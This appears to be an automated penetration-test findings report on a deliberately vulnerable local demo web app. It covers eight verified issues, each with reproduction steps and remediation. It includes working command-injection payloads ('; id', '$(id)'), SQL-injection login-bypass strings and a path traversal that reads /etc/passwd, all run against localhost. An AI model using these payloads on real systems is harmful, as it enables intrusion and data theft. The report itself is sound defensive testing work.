# Findings Report

Generated: 2026-12-14 12:24:25

Total findings: 8

## Summary

- critical: 1
- high: 3
- medium: 1
- low: 1
- info: 2

- candidate: 0
- verified: 8
- fixed: 0
- false_positive: 0
- accepted_risk: 0

## Findings

### fnd_7e157605 - OS command injection in /ping?host parameter

- Severity: critical
- CVSS: 9.8
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-78
- OWASP: A03:2021
- Endpoint: http://127.0.0.1:18080/ping?host=
- Parameter: host
- Assets: ast_edcd9309, ast_a005e1e9
- Verified at: 2026-12-14 12:23:15
- Verified by: Lenka Proofelli

#### Preconditions

Live in-scope target http://127.0.0.1:18080 must be reachable. Reproduction uses only the benign 'id' command. TARGET env var may override the base URL.

#### Reproduction

1. Baseline: GET http://127.0.0.1:18080/ping?host=127.0.0.1 -> HTTP 200, body "127.0.0.1".
2. Payload: GET http://127.0.0.1:18080/ping?host=127.0.0.1%3B%20id -> HTTP 200, body contains "127.0.0.1" followed by "uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)".
3. Payload: GET http://127.0.0.1:18080/ping?host=%24%28id%29 -> HTTP 200, body "uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)".
Both payloads execute the benign 'id' command, proving command execution. (PoC uses only the non-destructive 'id' command.)

#### Impact

The /ping endpoint passes the user-controlled 'host' query parameter directly to a shell command without sanitization. An unauthenticated attacker can inject arbitrary operating system commands (via ';', '$(...)', etc.), achieving full remote command execution as the web server process user (nobody). This can lead to complete compromise of the host, data exfiltration, lateral movement, and service disruption.

#### Remediation

Do not invoke a shell with user input. Use a fixed argument list (e.g. subprocess with shell=False and an explicit argv array), validate the host against a strict allowlist of formats (IP/hostname), and reject any input containing shell metacharacters. Run the service with least privilege and sandboxing.

#### Evidence

- ev_e0a4b1cc: Baseline GET /ping?host=127.0.0.1 (request/response)
  - SHA-256: e808e5fb7d6838ec7492933501e680fad7fa80997a95acb5e38de277b8c6d73b
  - Size: 710 B
  - Command: curl -sS -v "http://127.0.0.1:18080/ping?host=127.0.0.1"
- ev_cd7e3c56: Semicolon payload GET /ping?host=127.0.0.1; id (request/response)
  - SHA-256: dfeb1222a749e9e458b1654d650c5b2652e66acf7918daa288c3b3c3ddab8c3d
  - Size: 808 B
  - Command: curl -sS -v "http://127.0.0.1:18080/ping?host=127.0.0.1%3B%20id"
- ev_5c5fc152: Subshell payload GET /ping?host=$(id) (request/response)
  - SHA-256: 5eb132cd8e05797f2e54b581f8ac2fcc746b86ba5c5204ab0fe7af1bd60f6f65
  - Size: 771 B
  - Command: curl -sS -v "http://127.0.0.1:18080/ping?host=%24%28id%29"
- ev_8ee6d195: Go unit test reproducing command injection in /ping?host
  - SHA-256: 94201ebca601923f1c9e75cdb8fa4ef3920dbef0aa2d6d966627379fd85234c2
  - Size: 1534 B
- ev_d15baa86: go test -v ./poc/ (command injection) — PASS
  - SHA-256: 6fdbd8fe5ddad654cdbe2961eaad016397503af4131b7da42ff6ea2e81aa4239
  - Size: 357 B
  - Command: go test -v ./poc/
  - Exit code: 0
  - Environment: TARGET=http://127.0.0.1:18080
  - Environment: container=none
  - Environment: runner=go test via bundled go (host sandbox loopback)
- ev_3a29af35: Semicolon payload request GET /ping?host=127.0.0.1; id
  - SHA-256: 96430ad3889825c9a0e32dd4f305d3ea37ea141e03f1c11ba3c2c9db49a5f5bc
  - Size: 114 B
- ev_d1e0add4: Semicolon payload response (id command executed)
  - SHA-256: df52b93623b0528fb3baa95a15dc9fdae6fc61131dd3c32484b75fc38e61bea8
  - Size: 227 B
- ev_6bf43406: Subshell payload request GET /ping?host=$(id)
  - SHA-256: 30dec59febe690ad227d48f111776b92b58fbe0245e1f57618ced23f4770e275
  - Size: 110 B
- ev_32b1142e: Subshell payload response (id command executed)
  - SHA-256: dddcf63ad82391dc55889349cda744828afb9c55c0afa8f8565a70a2ffd56ad3
  - Size: 217 B

### fnd_01a31a77 - SQL injection / authentication bypass in /login

- Severity: high
- CVSS: 8.1
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-89
- OWASP: A03:2021
- Endpoint: http://127.0.0.1:18080/login
- Parameter: username
- Assets: ast_edcd9309, ast_e358b1b6
- Verified at: 2026-12-14 12:23:15
- Verified by: Lenka Proofelli

#### Preconditions

Live in-scope target http://127.0.0.1:18080 must be reachable. Reproduction uses only benign authentication-bypass payloads (no destructive SQL). TARGET env var may override the base URL.

#### Reproduction

1. Baseline: POST /login username=admin&password=[REDACTED] -> HTTP 200, "Welcome, admin (admin)."
2. Baseline: POST /login username=foo&password=[REDACTED] -> HTTP 200, "Invalid credentials."
3. Payload: POST /login username=admin' OR '1'='1'--&password=[REDACTED] -> HTTP 200, "Welcome, admin (admin)." (auth bypass)
4. Payload: POST /login username=admin'--&password=[REDACTED] -> HTTP 200, "Welcome, admin (admin)." (auth bypass)
The two payloads both authenticate as admin with an arbitrary/incorrect password, proving SQL injection in the login query.

#### Impact

The /login endpoint concatenates the username and password parameters directly into a SQL query without parameterization. An attacker can submit crafted credentials to bypass authentication and log in as an arbitrary user (demonstrated as admin) without knowing the password. Depending on the query structure this could also allow data exfiltration or modification via stacked/UNION injection.

#### Remediation

Use parameterized/prepared statements with bound parameters for all database queries. Never concatenate user input into SQL. Additionally enforce least-privilege database accounts and hash passwords with a strong KDF.

#### Evidence

- ev_217ad08f: Auth bypass payload username=admin' OR '1'='1'-- (full request/response trace)
  - SHA-256: 7229017cadf8ed3d4852e1ed1abeee845a864761af21a3266382132d250cc8ff
  - Size: 1422 B
  - Command: curl -sS --trace-ascii ./evidence/login_sqli_or_true.txt --data-urlencode "username=admin' OR '1'='1'--" --data-urlencode "password=anything" http://127.0.0.1:18080/login
- ev_94124dfd: Auth bypass payload username=admin'-- (full request/response trace)
  - SHA-256: dcb8a4d17db7aa9a060ef846ee57adf31fd4a810e9b45ab4ad6ddacc8768ceb9
  - Size: 1401 B
  - Command: curl -sS --trace-ascii ./evidence/login_sqli_comment.txt --data-urlencode "username=admin'--" --data-urlencode "password=anything" http://127.0.0.1:18080/login
- ev_600a253a: Go unit test reproducing SQL injection / auth bypass in POST /login
  - SHA-256: 6e751b649058a40c0be11e284bd3fa6b61c353028e65fe479296b376eb58f5e6
  - Size: 1611 B
- ev_9acaa801: go test -v ./poc/ (SQLi auth bypass) — PASS
  - SHA-256: 0963d7d3bc71ce8b988941f7af4815cc091e837c12ccf7065762102738187e9b
  - Size: 276 B
  - Command: go test -v ./poc/
  - Exit code: 0
  - Environment: TARGET=http://127.0.0.1:18080
  - Environment: container=none
  - Environment: runner=go test via bundled go (host sandbox loopback)
- ev_b49d0f4d: Auth bypass request username=admin' OR '1'='1'--
  - SHA-256: e7274545feefaa9752585045b2f74bda6f7a1576e373392bd023193367721fb6
  - Size: 222 B
- ev_0cd6a94c: Auth bypass response (Welcome, admin)
  - SHA-256: d834355f444922aad9b4695d3e732931a578ed86220852f8757cf7f649a26c39
  - Size: 557 B
- ev_12b4241e: Auth bypass request username=admin'--
  - SHA-256: 64ec5f30305c077bb8cfe8d3f8571b4ec8a7a258f2816e22c11daa2c56dbfc5c
  - Size: 201 B
- ev_ee51ce58: Auth bypass response (Welcome, admin) via comment payload
  - SHA-256: d834355f444922aad9b4695d3e732931a578ed86220852f8757cf7f649a26c39
  - Size: 557 B

### fnd_c4624796 - Path traversal / arbitrary file read in /download?file parameter

- Severity: high
- CVSS: 7.5
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-22
- OWASP: A01:2021
- Endpoint: http://127.0.0.1:18080/download?file=
- Parameter: file
- Assets: ast_b1c48d16, ast_7323d14a
- Verified at: 2026-12-14 12:14:40
- Verified by: Ansel Proofais

#### Reproduction

1. GET /download?file=welcome.txt -> 200 returns file content. 2. GET /download?file=../files/welcome.txt -> 200 returns the same content, confirming ../ is honored. 3. GET /download?file=nonexistent.txt -> 404 "Cannot read nonexistent.txt: [Errno 2] No such file or directory: '/app/files/nonexistent.txt'" (discloses base path).

#### Impact

The file parameter is used to construct a filesystem path under /app/files without sanitization. Directory traversal sequences are honored, allowing reading arbitrary files from the server (e.g. application source or the hidden flag referenced by the search notes).

#### Remediation

Resolve and canonicalize the path, verify it stays within an allow-listed directory, and do not reflect filesystem errors to users.

#### Evidence

- ev_d8651790: Path traversal ../files/welcome.txt returns file content
  - SHA-256: 0f19c17e7626b1397f6939f58704b33b5f5e2a1d0d42830054edcab977762481
  - Size: 122 B
  - Command: curl -i -s "http://127.0.0.1:18080/download?file=../files/welcome.txt"
- ev_ba15a66c: Error discloses /app/files base path
  - SHA-256: 38d0261a2c805142877b0915262fecc7a2160d42c836b820ac68bb368dd628a2
  - Size: 158 B
  - Command: curl -i -s "http://127.0.0.1:18080/download?file=nonexistent.txt"
- ev_d463e1df: Go reproduction test for path traversal in /download?file
  - SHA-256: 6b49db1a7175339afe4efdab62f98bb03f06b9457ac9032fe69300c2eb43d0cf
  - Size: 1899 B
  - Command: go test -v ./poc/ -run TestPathTraversalDownload
- ev_34d26411: Path traversal reproduction test run (exit 0)
  - SHA-256: dd0c7ae3180ed37fcbabe61f4d5c044fb3d96006dfb47b57f81f61c3dbf96d80
  - Size: 713 B
  - Command: go test -v ./poc/ -run TestPathTraversalDownload
  - Exit code: 0
  - Environment: TARGET=http://127.0.0.1:18080
  - Environment: container=none
  - Environment: network=sandbox-host
  - Environment: runner=sandbox-host go toolchain
- ev_7f1f79c7: Arbitrary file read of /etc/passwd outside /app/files
  - SHA-256: e6874f077a5c7863130d001b469ccdeff0f3d67596b6414011205850a1411e66
  - Size: 1058 B
  - Command: go test -v ./poc/ -run TestPathTraversalDownload (GET /download?file=../../../../etc/passwd)
- ev_2358a6d1: Arbitrary file read of /app/server.py application source
  - SHA-256: cacae5a790851148e2b5acd1cb896bacfdcbfebea536d7ecc265bb96b6c88026
  - Size: 10120 B
  - Command: go test -v ./poc/ -run TestPathTraversalDownload (GET /download?file=../server.py)
- ev_37508f7f: Baseline download of welcome.txt
  - SHA-256: 41792ed6869a34a6f9aa6596045366cd0f0a54105ec3e754a47e0f80f50c37a8
  - Size: 255 B
  - Command: go test -v ./poc/ -run TestPathTraversalDownload (GET /download?file=welcome.txt)
- ev_0bbcfac6: Path traversal ../files/welcome.txt returns file content
  - SHA-256: 4160a7d3960b5be6068310ef7d4b4743554c1928094c441cf026bb086df40638
  - Size: 264 B
  - Command: go test -v ./poc/ -run TestPathTraversalDownload (GET /download?file=../files/welcome.txt)

### fnd_fd068678 - SQL injection in /search?q parameter

- Severity: high
- CVSS: 8.1
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-89
- OWASP: A03:2021
- Endpoint: http://127.0.0.1:18080/search?q=
- Parameter: q
- Assets: ast_d70ba185, ast_e5422e5b
- Verified at: 2026-12-14 12:14:40
- Verified by: Ansel Proofais

#### Reproduction

1. GET /search?q=%27 -> HTTP 500 with body "SQL error: unrecognized token: \"'\"" (error-based SQLi). 2. GET /search?q=%27%20OR%20%271%27%3D%271 -> HTTP 200 returning BOTH notes (#1 Welcome and #2 TODO "Find the hidden flag"), demonstrating boolean/OR injection bypassing the filter.

#### Impact

The search query is concatenated into a SQLite statement without parameterization. An attacker can alter the query to bypass the search filter and read all rows (e.g. the hidden flag note), and potentially exfiltrate or modify data.

#### Remediation

Use parameterized queries / prepared statements; never concatenate user input into SQL.

#### Evidence

- ev_7e7152a5: Error-based SQLi response for q='
  - SHA-256: 7d7067c743aa63f3725f87468d2926fa59fdad2eaa82f75d2ef5b9bee5f5a359
  - Size: 176 B
  - Command: curl -i -s "http://127.0.0.1:18080/search?q=%27"
- ev_e5b2bee5: Boolean OR injection returns all notes
  - SHA-256: 03950d6cb8fc49477229b53806ff9d75dc97c99072306e721f217222596a56fd
  - Size: 194 B
  - Command: curl -i -s "http://127.0.0.1:18080/search?q=%27%20OR%20%271%27%3D%271"
- ev_85928cc1: Go reproduction test for SQL injection in /search?q
  - SHA-256: 6948106f3286563a117ca8ca38f6a267db3078aa0d6670cbc248bbf09e0ba005
  - Size: 1684 B
  - Command: go test -v ./poc/ -run TestSQLInjectionSearch
- ev_9cef2855: SQLi reproduction test run (exit 0)
  - SHA-256: 997a9af735868145f817ad2978209bfab12dd0883c8181f45d120b3967e44819
  - Size: 202 B
  - Command: go test -v ./poc/ -run TestSQLInjectionSearch
  - Exit code: 0
  - Environment: TARGET=http://127.0.0.1:18080
  - Environment: container=none
  - Environment: network=sandbox-host
  - Environment: runner=sandbox-host go toolchain
- ev_e67881e6: Error-based SQLi response (HTTP 500) for q='
  - SHA-256: e3a909a03485d32a6ef79788831ed824ebb2ba1bfcd440ad0abab0fefd785f5e
  - Size: 230 B
  - Command: go test -v ./poc/ -run TestSQLInjectionSearch (GET /search?q=%27)
- ev_85f89146: Boolean-based SQLi response returning all notes
  - SHA-256: 1aa3b6d9444fdecd56eca8d1e7b29ead5c897c4a544e13229972219f4175d3a3
  - Size: 720 B
  - Command: go test -v ./poc/ -run TestSQLInjectionSearch (GET /search?q=' OR '1'='1)
- ev_927eb9d5: Baseline filtered search response (single note)
  - SHA-256: 3daf0119b891eb5fdf7cf441c77404652f2098d1d695a2b6a13f2ad19c6f9d51
  - Size: 650 B
  - Command: go test -v ./poc/ -run TestSQLInjectionSearch (GET /search?q=Welcome)

### fnd_d96a1a2f - Default/weak credentials (admin/admin) on /login

- Severity: medium
- CVSS: 0.0
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-798
- OWASP: A07:2021
- Endpoint: http://127.0.0.1:18080/login
- Parameter: username,password
- Assets: ast_f45e39e0
- Verified at: 2026-12-14 12:14:40
- Verified by: Ansel Proofais

#### Reproduction

POST /login with body username=admin&password=[REDACTED] returns HTTP 200 "Welcome, admin (admin)." while username=foo&password=[REDACTED] returns "Invalid credentials."

#### Impact

The login endpoint accepts the well-known default credential admin/admin. No post-authentication functionality or session was observed in scope, so impact is limited in this demo.

#### Remediation

Remove default credentials; enforce strong password policy and account lockout.

#### Evidence

- ev_681b5899: Default credential admin/admin accepted
  - SHA-256: 6e1b954785cf63eac879e2d1fc17bcd643cdaa8a1fe98954ddcb1e06a4930a29
  - Size: 87 B
  - Command: curl -i -s -X POST http://127.0.0.1:18080/login -d "username=admin&password=admin"
- ev_29185875: Invalid credentials rejected for comparison
  - SHA-256: 89f01bff361c6f36287c621cc589f12795e6720123cbd885f28af782adf18407
  - Size: 84 B
  - Command: curl -i -s -X POST http://127.0.0.1:18080/login -d "username=foo&password=bar"
- ev_002f68a0: Go reproduction test for default credentials on /login
  - SHA-256: bf33dba97d9eb31de7d21ae8d52bf5e9239722730429d41b02412fdf1a4f8d29
  - Size: 1130 B
  - Command: go test -v ./poc/ -run TestWeakCredentialsLogin
- ev_e8fc5c3a: Weak credentials reproduction test run (exit 0)
  - SHA-256: 2bba6ed8c025042c764ffff5bc8ade5877e01824c0e019276328c3c35285b330
  - Size: 225 B
  - Command: go test -v ./poc/ -run TestWeakCredentialsLogin
  - Exit code: 0
  - Environment: network=sandbox-host
  - Environment: runner=sandbox-host go toolchain
  - Environment: TARGET=http://127.0.0.1:18080
  - Environment: container=none
- ev_80e40414: Default credential admin/admin accepted (Welcome, admin)
  - SHA-256: c8d77e4f5d071ff907d084db8873a99abfaf5c22c44e060124d957fe6995665f
  - Size: 588 B
  - Command: go test -v ./poc/ -run TestWeakCredentialsLogin (POST /login admin/admin)
- ev_a4c8e31b: Invalid credential baseline (Invalid credentials)
  - SHA-256: 5170ae552765000c5639f7d606abf5f7578ffbfa02e69246367f9a4f46330783
  - Size: 585 B
  - Command: go test -v ./poc/ -run TestWeakCredentialsLogin (POST /login foo/bar)

### fnd_f5ce7d86 - Server filesystem path disclosure via /download error message

- Severity: low
- CVSS: 0.0
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: CWE-209
- Endpoint: http://127.0.0.1:18080/download?file=
- Parameter: file
- Assets: ast_b1c48d16
- Verified at: 2026-12-14 12:14:40
- Verified by: Ansel Proofais

#### Reproduction

GET /download?file=nonexistent.txt returns "Cannot read nonexistent.txt: [Errno 2] No such file or directory: '/app/files/nonexistent.txt'".

#### Impact

Error messages reveal the absolute application path /app/files, aiding further path-traversal exploitation.

#### Remediation

Return generic error messages and log details server-side only.

#### Evidence

- ev_c72136e5: Filesystem path disclosed in error
  - SHA-256: 357115915a6544b18f0c0c6b3b0fd62c1a7477ed578018b4784644bbd714845a
  - Size: 94 B
  - Command: curl -i -s "http://127.0.0.1:18080/download?file=nonexistent.txt"
- ev_d7788b77: Go reproduction test for /download path disclosure
  - SHA-256: 459f663536dc261b5493f3a8e42ddc08460d0a14415b3750c4bc2259a1a5f2b4
  - Size: 533 B
  - Command: go test -v ./poc/ -run TestPathDisclosure
- ev_f0f8bf19: Path disclosure reproduction test run (exit 0)
  - SHA-256: 68cd9682378967857f388a2f9a90bdff1fbe5c606082b8c3581a66833a060400
  - Size: 255 B
  - Command: go test -v ./poc/ -run TestPathDisclosure
  - Exit code: 0
  - Environment: TARGET=http://127.0.0.1:18080
  - Environment: container=none
  - Environment: network=sandbox-host
  - Environment: runner=sandbox-host go toolchain
- ev_a0dee84c: Absolute path /app/files disclosed in download error
  - SHA-256: d3b77670fc4ddd819b5d4d9a28cd82e18401aef1ee63ed1e0d92d5ccc908412e
  - Size: 307 B
  - Command: go test -v ./poc/ -run TestPathDisclosure (GET /download?file=nonexistent.txt)

### fnd_525dd0c8 - HTTP Missing Security Headers

- Severity: info
- CVSS: 0.0
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- CWE: cwe-693
- Endpoint: http://127.0.0.1:18080
- Verified at: 2026-12-14 12:14:40
- Verified by: Ansel Proofais

#### Reproduction

Nuclei template "http-missing-security-headers" matched. Endpoint: http://127.0.0.1:18080 Matcher: permissions-policy

#### Impact

This template searches for missing HTTP security headers. The impact of these missing headers can vary.

#### Evidence

- ev_7c6f0afd: Nuclei request
  - SHA-256: 813ab8aa7318658ced9c8abafdaae57387c1fe872ba24a32c964dfdb610c0e0a
  - Size: 173 B
  - Command: nuclei -u http://127.0.0.1:18080 -t http/technologies/tech-detect.yaml -t http/misconfiguration/http-missing-security-headers.yaml -t http/miscellaneous/robots-txt.yaml -t http/miscellaneous/options-method.yaml
- ev_6025858e: Nuclei response
  - SHA-256: 132c3652f7cad080715c779affc3f8d711f059792e2006a3be7ff483976117f0
  - Size: 1372 B
  - Command: nuclei -u http://127.0.0.1:18080 -t http/technologies/tech-detect.yaml -t http/misconfiguration/http-missing-security-headers.yaml -t http/miscellaneous/robots-txt.yaml -t http/miscellaneous/options-method.yaml
- ev_7c037d57: Go reproduction test for missing security headers
  - SHA-256: 6da49c6024e233f06418b75b9366df046ec3e91030b01df7b46f4b00d2f37ee8
  - Size: 1075 B
  - Command: go test -v ./poc/ -run TestMissingSecurityHeaders
- ev_6a74c1d3: Missing security headers reproduction test run (exit 0)
  - SHA-256: da0e39ff40ae2c624bfb3ece89eb4f5caf586156ee08f0849947f8081d943ea1
  - Size: 500 B
  - Command: go test -v ./poc/ -run TestMissingSecurityHeaders
  - Exit code: 0
  - Environment: network=sandbox-host
  - Environment: runner=sandbox-host go toolchain
  - Environment: TARGET=http://127.0.0.1:18080
  - Environment: container=none
- ev_01a21c50: Root response headers (missing security headers)
  - SHA-256: 899a31a8dcece80a64924608a099b188d42a1f2cfdd1e9eec6049fc595e42209
  - Size: 1372 B
  - Command: go test -v ./poc/ -run TestMissingSecurityHeaders (GET /)

### fnd_94c3b0ae - Wappalyzer Technology Detection

- Severity: info
- CVSS: 0.0
- Status: verified
- Confidence: observed
- Proof basis: executed_live
- Endpoint: http://127.0.0.1:18080
- Verified at: 2026-12-14 12:14:40
- Verified by: Ansel Proofais

#### Reproduction

Nuclei template "tech-detect" matched. Endpoint: http://127.0.0.1:18080 Matcher: python

#### Evidence

- ev_e1314e53: Nuclei request
  - SHA-256: 187d4a8a7a7110b3f74c6d334d2df65f42411d7b397179e5ba9edbffac29736d
  - Size: 176 B
  - Command: nuclei -u http://127.0.0.1:18080 -t http/technologies/tech-detect.yaml -t http/misconfiguration/http-missing-security-headers.yaml -t http/miscellaneous/robots-txt.yaml -t http/miscellaneous/options-method.yaml
- ev_b8bb72bb: Nuclei response
  - SHA-256: 132c3652f7cad080715c779affc3f8d711f059792e2006a3be7ff483976117f0
  - Size: 1372 B
  - Command: nuclei -u http://127.0.0.1:18080 -t http/technologies/tech-detect.yaml -t http/misconfiguration/http-missing-security-headers.yaml -t http/miscellaneous/robots-txt.yaml -t http/miscellaneous/options-method.yaml
- ev_0c38a793: Go reproduction test for Server/Python fingerprint
  - SHA-256: be0ddcc50f75de86b78e74d000f5fc6ed3061b4fc2d7637918e4b0e87967a903
  - Size: 768 B
  - Command: go test -v ./poc/ -run TestTechDetect
- ev_70a0b94a: Tech detect reproduction test run (exit 0)
  - SHA-256: cb7434730ac751e4a09fa15d1efe904e5d2bba7df8adcbd00d79b8e66d265471
  - Size: 274 B
  - Command: go test -v ./poc/ -run TestTechDetect
  - Exit code: 0
  - Environment: TARGET=http://127.0.0.1:18080
  - Environment: container=none
  - Environment: network=sandbox-host
  - Environment: runner=sandbox-host go toolchain
- ev_30e75b08: Server header and Python fingerprint (root response)
  - SHA-256: 781da162d24afb721671bd2839c5ba0df19cc5e2b4ad66a10484b0e9e7eff09c
  - Size: 1372 B
  - Command: go test -v ./poc/ -run TestTechDetect (GET /)

